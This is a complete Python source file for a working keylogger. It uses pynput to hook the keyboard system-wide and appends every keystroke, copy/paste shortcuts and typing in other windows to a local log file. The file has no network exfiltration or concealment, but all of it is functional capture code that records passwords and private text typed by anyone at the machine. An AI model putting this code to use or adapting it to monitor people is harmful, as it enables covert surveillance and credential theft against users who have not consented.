from pathlib import Path
from pynput.keyboard import Key, KeyCode, Listener


def start_keypen_listener(log_path: Path | str = "log.txt") -> Listener:
    """Start a pynput keyboard listener that appends keystrokes to log_path."""
    target = Path(log_path)
    target.parent.mkdir(parents=True, exist_ok=True)
    target.touch(exist_ok=True)  # exists immediately at startup

    ctrl_count = 0  # counts held Ctrl keys (handles both Ctrl_L and Ctrl_R)

    # Windows reports Ctrl+C/V/X as ASCII control chars; Linux/macOS report the letter.
    CTRL_CHAR_MAP = {
        "\x03": "C",
        "\x16": "V",
        "\x18": "X",
    }

    def _append(text: str) -> None:
        with target.open("a", encoding="utf-8") as f:
            f.write(text)

    def write_to_file(key):
        nonlocal ctrl_count

        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_count += 1
            return

        if ctrl_count > 0 and isinstance(key, KeyCode):
            char = key.char or ""
            if char in CTRL_CHAR_MAP:
                _append(f"[cntrl+{CTRL_CHAR_MAP[char]}]")
            elif char.lower() in ("c", "v", "x"):
                _append(f"[cntrl+{char.upper()}]")
            return

        letter = str(key).replace("'", "")

        if letter == "Key.space":
            letter = " "
        elif letter == "Key.backspace":
            letter = "[BACKSPACE]"
        elif letter == "Key.enter":
            letter = "\n"
        elif letter in (
            "Key.shift",
            "Key.shift_l",
            "Key.shift_r",
            "Key.caps_lock",
        ):
            letter = ""

        _append(letter)

    def on_release(key):
        nonlocal ctrl_count
        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_count = max(0, ctrl_count - 1)

    listener = Listener(on_press=write_to_file, on_release=on_release)
    listener.start()
    return listener


if __name__ == "__main__":
    import sys

    log_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("log.txt")
    print(f"Logging to: {log_path.resolve()}")
    print("Type in ANOTHER window to test Ctrl+C. Ctrl+C here stops.\n")

    _listener = start_keypen_listener(log_path)
    try:
        _listener.join()
    except KeyboardInterrupt:
        _listener.stop()
        print("Stopped.")